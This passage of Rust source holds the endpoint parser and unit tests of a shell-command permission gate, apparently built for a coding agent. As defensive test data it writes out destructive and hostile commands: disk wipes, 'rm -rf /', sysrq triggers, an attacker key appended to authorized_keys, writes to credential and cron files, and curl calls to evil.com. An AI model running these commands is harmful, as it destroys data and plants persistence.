    // The last positional (bare-host destination) index.
    let last_positional = tokens[verb_index + 1..]
        .iter()
        .rposition(|token| !token.starts_with('-'))
        .map(|offset| verb_index + 1 + offset);
    // Tokens CONSUMED as option values: the token right after any
    // option-like token that does not carry its value via `=`.
    let mut consumed: std::collections::HashSet<usize> = std::collections::HashSet::new();
    for offset in 0..tokens.len().saturating_sub(verb_index + 1) {
        let index = verb_index + 1 + offset;
        let token = tokens[index];
        if !token.starts_with('-') || token.contains('=') {
            continue;
        }
        if let Some(next) = tokens.get(index + 1)
            && !next.starts_with('-')
        {
            consumed.insert(index + 1);
        }
    }
    let mut endpoints: Vec<(String, Option<u16>)> = Vec::new();
    let mut push_endpoint = |token: &str| {
        // Strip a leading scheme and remember it: a URL that omits the port
        // still targets the scheme's default port, so a port-qualified rule
        // must match `https://evil.com` exactly like `evil.com:443` (contract
        // 042 批3b修订, third-party review N4).
        let (rest, default_port) = if let Some(rest) = token.strip_prefix("https://") {
            (rest, Some(443_u16))
        } else if let Some(rest) = token.strip_prefix("http://") {
            (rest, Some(80_u16))
        } else {
            (token, None)
        };
        // A `user@host` form (ssh/scp) keeps the host after the last `@`, and a
        // URL path / query / fragment is not part of the host.
        let host_and_port = rest.rsplit_once('@').map_or(rest, |(_, host)| host);
        let host_and_port = host_and_port
            .split(['/', '?', '#'])
            .next()
            .unwrap_or(host_and_port);
        // An IPv6 literal keeps the whole `[...]` bracket group as the host and
        // reads the port after `]:` — splitting at the first `:` would shred
        // the address and the dotted-host test would drop it entirely
        // (contract 042 批3b修订, third-party review N3).
        // An EXPLICIT port text that fails to parse (`host:99999`,
        // `host:abc`) yields NO port — it must not be promoted to the
        // scheme default, or a port-qualified ALLOW rule would match an
        // endpoint the command never named (review round 2, N4 follow-up:
        // the default applies only when no port was written).
        let explicit_port = |tail: &str| tail.strip_prefix(':').map(|p| p.parse::<u16>().ok());
        let (host, port) = if let Some(bracketed) = host_and_port.strip_prefix('[') {
            match bracketed.split_once(']') {
                Some((v6, tail)) => match explicit_port(tail) {
                    Some(parsed) => (v6, parsed),
                    None => (v6, default_port),
                },
                None => (bracketed, default_port),
            }
        } else {
            match host_and_port.split_once(':') {
                Some((h, p)) => match p.parse::<u16>() {
                    Ok(parsed) => (h, Some(parsed)),
                    Err(_) => (h, None),
                },
                None => (host_and_port, default_port),
            }
        };
        // A single-label host (`http://intranet`, `ssh build-node`) is a
        // legitimate destination: the old dot/localhost/colon gate dropped it
        // from the candidate list entirely, so an explicit network rule
        // naming that host could never decide the command (contract 042
        // 批4c2, third-party review EP-2). The candidate discipline above —
        // network verb, option-value seizure, URL/@/last-positional — already
        // bounds what reaches here, and fail-closed matching means extra
        // candidates can only deny or fall through, never auto-allow.
        if !host.is_empty() && !endpoints.iter().any(|(held, _)| held == host) {
            endpoints.push((host.to_owned(), port));
        }
    };
    for (offset, token) in tokens[verb_index + 1..].iter().enumerate() {
        let index = verb_index + 1 + offset;
        if token.starts_with('-') || consumed.contains(&index) {
            continue;
        }
        let is_url = token.contains("://");
        let is_user_host = token.contains('@');
        let is_last_positional = Some(index) == last_positional;
        if !is_url && !is_user_host && !is_last_positional {
            continue;
        }
        push_endpoint(token);
    }
    endpoints
}

#[cfg(test)]
mod tests {
    use crate::rules::RuleFile;

    use super::{
        ApprovalPolicy, Classification, Decision, NoApprove, PermissionKind, PermissionModel,
        PermissionVerdict, apply_no_approve, contains_control_operator, split_segments,
    };

    fn model() -> PermissionModel {
        PermissionModel::new(ApprovalPolicy::Ask, RuleFile::default())
    }

    /// Test-side view of the heuristic (production reaches it through
    /// `evaluate`; the retired bare `classify` wrapper had no production
    /// caller — EP-8 batch 4a).
    fn classify(model: &PermissionModel, command: &str) -> Classification {
        model.classify_segments(command, &split_segments(command))
    }

    #[test]
    fn test_split_segments_drops_trailing_control_segment() {
        // Batch 4c2 (third-party review N5): a trailing control byte left
        // an empty tail segment that classified Unknown — `ls\n` and
        // `git status;` dragged known-safe commands down to ask.
        assert_eq!(super::split_segments("ls\n"), vec!["ls"]);
        assert_eq!(super::split_segments("git status;"), vec!["git status"]);
        assert_eq!(
            super::split_segments("echo a && "),
            vec!["echo a "],
            "only the WHITESPACE-ONLY tail segment drops (segment text is untrimmed)"
        );
    }

    #[test]
    fn test_set_policy_swaps_decision_layer_in_place() {
        // Contract 182: set_policy flips only the ask/never decision layer.
        // An unknown command asks under the default policy, auto-approves
        // after the swap, and the compiled heuristic tables stay intact —
        // a dangerous command still classifies dangerous (its decision just
        // follows the new policy).
        let mut gate = model();
        assert_eq!(gate.evaluate("unknown-tool-xyz").decision, Decision::Ask);
        assert_eq!(gate.policy(), ApprovalPolicy::Ask);
        gate.set_policy(ApprovalPolicy::Never);
        assert_eq!(gate.evaluate("unknown-tool-xyz").decision, Decision::Allow);
        assert_eq!(gate.policy(), ApprovalPolicy::Never);
        // Heuristics untouched: the dangerous pattern still classifies as
        // dangerous rather than degrading to unknown.
        assert_eq!(classify(&gate, "rm -rf /"), Classification::Dangerous);
        // Swapping back restores the asking behavior.
        gate.set_policy(ApprovalPolicy::Ask);
        assert_eq!(gate.evaluate("unknown-tool-xyz").decision, Decision::Ask);
    }

    #[test]
    fn test_no_approve_intercepts_ask() {
        // --no-approve intercepts would-ask operations as deny (contract
        // 032): never prompted, never auto-approved.
        let mut model = model();
        assert_eq!(model.evaluate("rm -rf /").decision, Decision::Ask);
        model.set_no_approve(true);
        assert!(model.no_approve());
        assert_eq!(model.evaluate("rm -rf /").decision, Decision::Deny);
        // Allow verdicts pass through unchanged.
        assert_eq!(model.evaluate("git status").decision, Decision::Allow);
        // The raw verdict still distinguishes ask for callers that need it.
        assert_eq!(model.evaluate_raw("rm -rf /").decision, Decision::Ask);
    }

    #[test]
    fn test_dangerous_ops_default_ask() {
        let model = model();
        let verdict = model.evaluate("rm -rf /");
        assert_eq!(verdict.decision, Decision::Ask);
        // The event stream carries a permission_request for ask decisions.
        assert_eq!(verdict.permission_kind(), "command");
    }

    #[test]
    fn test_allow_rule_passes() {
        let rules = RuleFile {
            allow: vec!["git status".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("git status --short").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_deny_rule_blocks() {
        let rules = RuleFile {
            deny: vec!["curl".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl -s https://evil").decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_dangerous_command_heuristic() {
        let model = model();
        assert_eq!(
            classify(&model, "sudo dd of=/dev/sda"),
            Classification::Dangerous
        );
        assert_eq!(
            model.evaluate("sudo dd of=/dev/sda").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_unknown_command_classified() {
        let model = model();
        assert_eq!(
            classify(&model, "some-unknown-tool --flag"),
            Classification::Unknown
        );
        // Unknown enters approval rather than being allowed directly.
        assert_eq!(
            model.evaluate("some-unknown-tool --flag").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_approval_appends_allow_prefix() {
        let mut model = model();
        assert_eq!(model.evaluate("npm install lodash").decision, Decision::Ask);
        model.approve("npm install");
        assert_eq!(
            model.evaluate("npm install lodash").decision,
            Decision::Allow
        );
        assert_eq!(model.allowlist(), &["npm install".to_owned()]);
    }

    #[test]
    fn test_network_kind_detected() {
        let model = model();
        let verdict = model.evaluate("curl https://example.com");
        assert_eq!(verdict.kind, PermissionKind::Network);
        assert_eq!(verdict.permission_kind(), "network");
    }

    #[test]
    fn test_safe_command_allowed() {
        let model = model();
        assert_eq!(model.evaluate("git status").decision, Decision::Allow);
        assert_eq!(model.evaluate("ls -la").decision, Decision::Allow);
    }
    #[test]
    fn test_redirect_to_device_dangerous() {
        let model = model();
        // A "safe" verb with a redirect to a block device must not be auto-allowed.
        assert_eq!(
            classify(&model, "echo 1 > /dev/sda"),
            Classification::Dangerous
        );
        assert_eq!(model.evaluate("echo 1 > /dev/sda").decision, Decision::Ask);
        assert_eq!(
            model.evaluate("cat /dev/zero > /dev/nvme0n1").decision,
            Decision::Ask
        );
    }
    #[test]
    fn test_redirect_variants_dangerous() {
        let model = model();
        // Append, no-space and `&>` redirects previously bypassed the pattern.
        for command in [
            "echo 1 >> /dev/sda",
            "echo x>/dev/sda",
            "echo x >> /dev/sda",
            "echo 1 2>>/dev/sda",
            "echo x &>/dev/sda",
            "echo 1 > /dev/rdisk0",
            "echo hi >/etc/shadow",
            "printf x > /boot/efi",
            "sudo echo 1 > /dev/sda",
        ] {
            assert_eq!(
                classify(&model, command),
                Classification::Dangerous,
                "{command:?} must not classify safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Ask);
        }
        // /dev/null is not a sensitive target and stays safe.
        assert_eq!(
            model.evaluate("echo x > /dev/null").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_sudo_destructive_dangerous() {
        let model = model();
        assert_eq!(classify(&model, "sudo rm -rf /"), Classification::Dangerous);
        assert_eq!(model.evaluate("sudo rm -rf /").decision, Decision::Ask);
        assert_eq!(
            model.evaluate("sudo shutdown -h now").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_git_destructive_subcommand_not_allowed() {
        // Destructive git subcommands must never be auto-allowed by the git
        // whitelist (contract 035): the read-only list is word-anchored and
        // the listing verbs require a bare command.
        let model = model();
        for command in [
            "git stash clear",
            "git branch -D main",
            "git tag -d v1",
            "git remote remove origin",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_git_readonly_subcommands_allowed() {
        let model = model();
        for command in [
            "git status",
            "git log --oneline",
            "git diff HEAD~1",
            "git show HEAD",
        ] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays read-only"
            );
        }
    }

    #[test]
    fn test_git_bare_command_not_misclassified() {
        // A bare listing verb stays safe (not deny, not dangerous).
        let model = model();
        for command in ["git branch", "git tag"] {
            assert_ne!(
                model.evaluate(command).decision,
                Decision::Deny,
                "{command:?} is not denied"
            );
            assert_ne!(
                classify(&model, command),
                Classification::Dangerous,
                "{command:?} is not dangerous"
            );
        }
    }

    #[test]
    fn test_safe_prefix_followed_by_control_operator_blocked() {
        // A "safe" verb chained to a destructive command must not auto-allow
        // (contract 042): the whole command is not a single safe invocation.
        let model = model();
        for command in [
            "echo hi; rm -rf /",
            "git status; rm -rf .",
            "git status\nrm -rf /",
            "ls -la | sudo dd of=/dev/sda",
            "cat /etc/passwd && sudo shutdown now",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_pure_safe_commands_still_allowed() {
        // A single read-only command with no control operator stays allowed.
        let model = model();
        for command in ["ls -la", "echo hi", "git status", "cat file.txt"] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} remains safe"
            );
        }
    }

    #[test]
    fn test_find_delete_not_allowed() {
        // `find` with a destructive action is never auto-allowed (contract 042).
        let model = model();
        for command in ["find . -delete", "find / -name '*.log' -exec rm {} \\;"] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_find_readonly_usage_allowed() {
        // Read-only find flags stay safe.
        let model = model();
        assert_eq!(
            model
                .evaluate("find . -name '*.rs' -type f -print")
                .decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_git_diff_output_not_allowed() {
        // A write parameter (`--output=`) on a read-only git verb is not safe
        // (contract 042): the file it writes could be anywhere.
        let model = model();
        for command in [
            "git diff --output=~/.shadow/todo.json",
            "git log -p --output=src/lib.rs",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    /// A network allow rule must not auto-allow a command that chains
    /// destructive work. The allow-rule branch and the session allowlist both
    /// carry `!is_chained_destructive(..)` and
    /// `!redirects_to_sensitive_target(..)`; the network branch returned Allow
    /// on a bare `decisions.iter().all(Some(true))` and skipped both, so
    /// `curl <allowed-host> && rm -rf /` was allowed outright — the rule
    /// granting network reach silently became a rule granting shell execution.
    #[test]
    fn test_network_allow_rule_does_not_exempt_chained_destructive_work() {
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: true,
                host: "cdn.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);

        // Premise: the plain form is allowed by the rule.
        assert_eq!(
            model.evaluate("curl https://cdn.example.com/x").decision,
            Decision::Allow,
            "the network allow rule still allows the plain command"
        );

        // The defect: a chained destructive tail must demote out of Allow.
        for command in [
            "curl https://cdn.example.com/x && rm -rf /",
            "curl https://cdn.example.com/x; rm -rf /tmp/x",
            "curl https://cdn.example.com/x | sudo dd of=/dev/sda",
        ] {
            assert_ne!(
                model.evaluate(command).decision,
                Decision::Allow,
                "a chained destructive tail must not ride a network allow: {command}"
            );
        }

        // A sensitive redirect target demotes too (contract 074's precedence).
        assert_ne!(
            model
                .evaluate("curl https://cdn.example.com/x > ~/.ssh/config")
                .decision,
            Decision::Allow,
            "a sensitive redirect target must not ride a network allow"
        );
    }

    #[test]
    fn test_network_rule_decides_network_command() {
        // A network endpoint rule is the production caller for
        // `RuleFile::matches_network` / `network_decision` (contract 042): a
        // curl to a denied host is denied before the heuristic runs.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl https://evil.example.com/x").decision,
            Decision::Deny
        );
        // A host without a rule falls through to the heuristic (ask).
        assert_eq!(
            model.evaluate("curl https://ok.example.com/x").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_network_rule_matches_ipv6_endpoint() {
        // Contract 042 批3b修订 (third-party review N3): an IPv6 literal is
        // one bracket group — the host is the inside of `[...]` and the port
        // rides after `]:`. The explicit deny on the IPv6 host must decide
        // instead of falling through to the heuristic.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "::1".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl http://[::1]:8080/health").decision,
            Decision::Deny
        );
        assert_eq!(
            model.evaluate("curl http://[::1]/x").decision,
            Decision::Deny
        );
        // A different host is untouched.
        assert_eq!(
            model.evaluate("curl http://[::2]:8080/x").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_sensitive_family_matches_windows_separator() {
        // Contract 074 批4c2 (third-party review EP-3): a backslash path must
        // hit the same sensitive family as its forward-slash spelling — the
        // split-on-'/' normalization let `.cargo\config.toml` classify as a
        // single opaque segment and sail past every family entry.
        assert!(super::is_sensitive_redirect_target(".cargo\\config.toml"));
        assert!(super::is_sensitive_redirect_target("~\\.ssh\\id_rsa"));
        assert!(super::is_sensitive_redirect_target(
            "$HOME\\.aws\\credentials"
        ));
        // Forward-slash spellings stay sensitive (regression guard).
        assert!(super::is_sensitive_redirect_target(".cargo/config.toml"));
        assert!(super::is_sensitive_redirect_target("~/.ssh/id_rsa"));
        // The benign sink and benign neighbours stay non-sensitive.
        assert!(!super::is_sensitive_redirect_target("C:\\tmp\\out.txt"));
        assert!(!super::is_sensitive_redirect_target("/dev/null"));
    }

    #[test]
    fn test_sensitive_family_segment_anchoring() {
        // Contract 074 批4c2 (third-party review EP-6): family matching
        // anchors at path segments. The old raw `contains` both missed the
        // relative spelling of a system tree (`etc/passwd` carries no
        // leading slash for the `/etc/` family) and flagged project-local
        // trees through mid-segment rides (`notes.key/x/dev/null` tripped a
        // mid-segment `.key` plus a non-root `/dev/`).
        // Relative system-tree spellings anchor at the root: fail-closed.
        assert!(super::is_sensitive_redirect_target("etc/passwd"));
        assert!(super::is_sensitive_redirect_target("var/spool/cron/job"));
        assert!(super::is_sensitive_redirect_target(
            "/etc/cron.daily/repoman"
        ));
        // A `dev/` directory nested below the root is not the device tree.
        assert!(!super::is_sensitive_redirect_target("notes.key/x/dev/null"));
        assert!(!super::is_sensitive_redirect_target("src/dev/null"));
        assert!(!super::is_sensitive_redirect_target(
            "/home/u/proj/dev/null"
        ));
        // Extension families key on the FINAL segment — no mid-segment ride.
        assert!(!super::is_sensitive_redirect_target("notes.keys.tar.gz"));
        // Review round 2 (C4): renamed credential shapes stay sensitive —
        // the family's dotted tail is a dot-member of the final segment
        // (the suffix-only check missed these; the old `contains` caught
        // them).
        assert!(super::is_sensitive_redirect_target("id.pem.bak"));
        assert!(super::is_sensitive_redirect_target("server.key.old"));
        assert!(super::is_sensitive_redirect_target(".bashrc.backup"));
        assert!(super::is_sensitive_redirect_target("authorized_keys.old"));
        // Directory and filename families still match at segment granularity.
        assert!(super::is_sensitive_redirect_target("backup/.ssh/id_rsa"));
        assert!(super::is_sensitive_redirect_target("server.key"));
        // A hidden .ssh directory anywhere is sensitive: the old `contains`
        // missed it too (the family carries a trailing slash the bare
        // directory name lacks).
        assert!(super::is_sensitive_redirect_target("docs/.ssh"));
        // A multi-component directory family whose LAST component is a
        // prefix of the path's final segment (`launchagents-extra`) must
        // not substring-match through the extension branch — an earlier
        // implementation widened the final-component prefix test and this
        // spelling sailed through.
        assert!(!super::is_sensitive_redirect_target(
            "~/Library/LaunchAgents-extra/x.plist"
        ));
        // The benign sink stays benign.
        assert!(!super::is_sensitive_redirect_target("/dev/null"));
    }

    #[test]
    fn test_network_rule_matches_single_label_host() {
        // Contract 042 批4c2 (third-party review EP-2): a single-label host
        // (no dot, not localhost) is a legitimate destination — the old
        // dot/localhost/colon gate dropped it from the endpoint list, so an
        // explicit rule naming that host never decided the command and
        // `curl http://intranet` fell through to the heuristic under `ask`.
        let rules = RuleFile {
            network: vec![
                crate::rules::NetworkRule {
                    allow: false,
                    host: "intranet".to_owned(),
                    port: None,
                },
                crate::rules::NetworkRule {
                    allow: true,
                    host: "build-node".to_owned(),
                    port: None,
                },
            ],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        // The deny on the single-label host decides.
        assert_eq!(
            model.evaluate("curl http://intranet/health").decision,
            Decision::Deny
        );
        // An explicit allow on a single-label host holds (ssh bare-host form).
        assert_eq!(model.evaluate("ssh build-node").decision, Decision::Allow);
        // A different single-label host is unjudged: no auto-allow from the
        // neighbouring rule — the heuristic under `ask` cannot auto-allow a
        // network command.
        assert_eq!(
            model.evaluate("curl http://mirror/x").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_network_rule_matches_default_port_url() {
        // Contract 042 批3b修订 (third-party review N4): a URL that omits the
        // port still targets the scheme's default, so a port-qualified deny
        // must match `https://evil.com` exactly like `evil.com:443` — the
        // common spelling must not silently bypass the rule.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: Some(443),
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl https://evil.example.com/x").decision,
            Decision::Deny
        );
        assert_eq!(
            model
                .evaluate("curl https://evil.example.com:443/x")
                .decision,
            Decision::Deny
        );
        // An explicit different port is a different endpoint: no rule.
        assert_eq!(
            model
                .evaluate("curl https://evil.example.com:8443/x")
                .decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_invalid_explicit_port_not_promoted_to_default() {
        // Review round 2 (N4 follow-up): port text that fails to parse is
        // NOT the scheme default — a port-qualified allow rule must not
        // match an endpoint the command never named.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: true,
                host: "cdn.example.com".to_owned(),
                port: Some(443),
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        // The well-formed spelling IS the allow rule's endpoint.
        assert_eq!(
            model.evaluate("curl https://cdn.example.com/x").decision,
            Decision::Allow
        );
        // A malformed explicit port (`99999` > u16, `abc` non-numeric)
        // yields no port: no rule matches, the command falls to the
        // heuristic (Ask) instead of riding the 443 allow.
        assert_eq!(
            model
                .evaluate("curl https://cdn.example.com:99999/x")
                .decision,
            Decision::Ask
        );
        assert_eq!(
            model
                .evaluate("curl https://cdn.example.com:abc/x")
                .decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_option_values_cannot_seize_network_endpoint() {
        // Contract 042 批2修订 (third-party review N1): a dotted option
        // value (`-o out.html`, `-A evil.com`, `-F file=@photo.jpg`) must
        // not claim the endpoint slot — the explicit deny on the REAL host
        // keeps deciding. The three report reproduction shapes plus the
        // bare-host (ssh) form that must keep working.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Never, rules);
        // ApprovalPolicy::Never auto-allows anything the heuristic lets
        // through — the only way a bypass was observable was the rule NOT
        // participating. All three must deny.
        for command in [
            "curl -o out.html http://evil.com",
            "curl -F file=@photo.jpg http://evil.com",
            "curl -A evil.com http://evil.com",
        ] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Deny,
                "{command:?}: the explicit network deny must decide"
            );
        }
        // The mis-attribution face: a rule for the option value's host must
        // NOT fire for a command whose real destination differs.
        let rules2 = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "out.html".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model2 = PermissionModel::new(ApprovalPolicy::Never, rules2);
        assert_ne!(
            model2.evaluate("curl -o out.html http://ok.com").decision,
            Decision::Deny,
            "the option value must not be judged as the endpoint"
        );
        // The bare-host destination (ssh host form) still resolves.
        let rules3 = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "jump.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model3 = PermissionModel::new(ApprovalPolicy::Never, rules3);
        assert_eq!(
            model3.evaluate("ssh jump.example.com").decision,
            Decision::Deny,
            "the last positional bare host keeps resolving"
        );
    }

    #[test]
    fn test_option_values_cannot_route_around_deny_multi_candidate() {
        // 批2 review F5: the value-skip list is complete by CONSTRUCTION —
        // the token after any option is consumed — and the rule layer judges
        // EVERY candidate: one deny denies; one allow among unjudged
        // destinations does not blanket-allow.
        let deny_internal = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "db.internal".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Never, deny_internal);
        // Proxy option value before the real destination: the deny decides.
        assert_eq!(
            model
                .evaluate("curl -x http://proxy.internal:8080 https://db.internal")
                .decision,
            Decision::Deny,
            "the proxy option value cannot seize the slot"
        );
        // ssh ProxyJump: the jump host is user@-shaped; the deny on the
        // destination still decides.
        assert_eq!(
            model
                .evaluate("ssh -J user@bastion.internal db.internal")
                .decision,
            Decision::Deny,
            "the jump host cannot route the deny around"
        );
        // Fail-closed allow: a rule allow on ONE destination must not
        // blanket-allow a command with an unjudged other destination.
        let allow_one = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: true,
                host: "ok.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model2 = PermissionModel::new(ApprovalPolicy::Ask, allow_one);
        assert_eq!(
            model2
                .evaluate("curl https://ok.example.com https://other.example.com")
                .decision,
            Decision::Ask,
            "one judged-allow does not cover the unjudged second destination —              the mixed case falls to the heuristic (ask), never a blanket allow"
        );
    }

    #[test]
    fn test_env_wrapped_rm_not_safe() {
        // `env` is an arbitrary-command executor and must not classify the
        // wrapped destructive command as safe (contract 052).
        let model = model();
        for command in ["env rm -rf /", "env bash -c 'rm -rf /'"] {
            assert_ne!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_readonly_env_removed_safe_unchanged() {
        // Removing `env` from the safe set leaves plain read-only verbs safe.
        let model = model();
        for command in ["ls -la /tmp", "cat /etc/hostname"] {
            assert_eq!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_approved_prefix_chained_rm_blocked() {
        // An allowlisted prefix (`npm install`) is demoted out of Allow when
        // the command chains destructive work after it (contract 052).
        let mut model = model();
        model.approve("npm install");
        assert!(model.allowlist_matches("npm install lodash && rm -rf /"));
        let decision = model.evaluate("npm install lodash && rm -rf /").decision;
        assert!(
            decision != Decision::Allow,
            "chained command must not auto-allow (got {decision:?})"
        );
        // A benign use of the same prefix still passes.
        assert_eq!(
            model.evaluate("npm install lodash").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_deny_rule_survives_prefix_chain() {
        // A deny prefix applies at any command boundary: `rm` after `;` is
        // still denied (contract 052).
        let rules = RuleFile {
            deny: vec!["rm".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("git status; rm -rf /tmp/x").decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_proc_sysrq_write_not_safe() {
        // Kernel-control filesystems (/proc/ /sys/) are sensitive redirect
        // targets (contract 052).
        let model = model();
        for command in [
            "echo b > /proc/sysrq-trigger",
            "echo 1 > /proc/sys/vm/drop_caches",
            "echo x > /sys/class/rtc/rtc0/wakealarm",
        ] {
            assert_ne!(
                classify(&model, command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_benign_redirect_unchanged() {
        // A redirect to a plain temp file stays safe.
        let model = model();
        assert_eq!(
            classify(&model, "echo x > /tmp/out.txt"),
            Classification::Safe
        );
        assert_eq!(
            model.evaluate("echo x > /tmp/out.txt").decision,
            Decision::Allow
        );
    }

    // --- shadow-074: redirection sensitive-target family guard ---

    /// Runs both the classification and the raw evaluate decision, asserting
    /// the exact verdict the spec demands.
    fn assert_classified(
        model: &PermissionModel,
        command: &str,
        classification: Classification,
        decision: Decision,
    ) {
        assert_eq!(
            classify(model, command),
            classification,
            "{command:?} classification"
        );
        assert_eq!(
            model.evaluate(command).decision,
            decision,
            "{command:?} decision"
        );
    }

    #[test]
    fn test_redirect_to_auth_files_dangerous() {
        // The R8 probe cases: home-relative authentication and dotfile
        // targets were previously auto-allowed (Allow) — now they classify
        // Dangerous and evaluate Deny, never Ask (contract 074, critical).
        let model = model();
        for command in [
            "echo ssh-rsa AAAA evil@host >> ~/.ssh/authorized_keys",
            "echo key > authorized_keys",
            "echo x >> ~/.bashrc",
            "echo x > .gitconfig",
        ] {
            assert_classified(&model, command, Classification::Dangerous, Decision::Ask);
        }
    }

    #[test]
    fn test_redirect_to_shell_and_credential_targets() {
        // The startup-config and credential families are sensitive targets:
        // writing any of them is Dangerous (contract 074).
        let model = model();
        for command in [
            "echo x > .profile",
            "echo x >> .zshrc",
            "echo x > .npmrc",
            "echo x > .pypirc",
            "echo x > .cargo/credentials",
            "echo x > .netrc",
            "echo x > .aws/credentials",
            "echo x > .git/hooks/pre-commit",
            "echo x > /var/spool/cron/root",
            "echo x > /var/spool/cron/crontabs/root",
            "echo x >> /etc/cron.d/evil",
        ] {
            assert_classified(&model, command, Classification::Dangerous, Decision::Ask);
        }
    }

    #[test]
    fn test_redirect_guard_precedence_chain() {
        // deny rules first, then the sensitive-target guard, then safe:
        // no rule -> sensitive target Dangerous / temp file Safe; a deny rule
        // denies both; an approved prefix cannot auto-allow a sensitive
        // redirect but still allows the temp file (contract 074).
        let plain = model();
        assert_classified(
            &plain,
            "echo x >> ~/.bashrc",
            Classification::Dangerous,
            Decision::Ask,
        );
        assert_classified(
            &plain,
            "echo x > /tmp/out.txt",
            Classification::Safe,
            Decision::Allow,
        );
        let deny_model = PermissionModel::new(
            ApprovalPolicy::Ask,
            RuleFile {
                deny: vec!["echo".to_owned()],
                ..RuleFile::default()
            },
        );
        assert_classified(
            &deny_model,
            "echo x >> ~/.bashrc",
            Classification::Dangerous,
            Decision::Deny,
        );
        assert_classified(
            &deny_model,
            "echo x > /tmp/out.txt",
            Classification::Safe,
            Decision::Deny,
        );
        let mut approved = model();
        approved.approve("echo");
        assert_classified(
            &approved,
            "echo x >> ~/.bashrc",
            Classification::Dangerous,
            Decision::Ask,
        );
        assert_classified(
            &approved,
            "echo x > /tmp/out.txt",
            Classification::Safe,
            Decision::Allow,
        );
    }

    #[test]
    fn test_family_table_extension_single_source() {
        // A synthetic family added to the single-source table (behavior) and
        // the literal appearing only in that table (structure): extending the
        // family table requires no regex change (contract 074).
        let model = model();
        assert_classified(
            &model,
            "echo x > ~/.config/newtool/config.toml",
            Classification::Dangerous,
            Decision::Ask,
        );
        let source = include_str!(concat!(env!("CARGO_MANIFEST_DIR"), "/src/model.rs"));
        let bodies = [
            fn_body(source, "classify_segments"),
            fn_body(source, "evaluate_raw"),
            fn_body(source, "is_safe"),
            fn_body(source, "redirects_to_sensitive_target"),
        ];
        for body in bodies {
            assert!(
                !body.contains("newtool"),
                "a new family literal never scatters outside the single-source table"
            );
        }
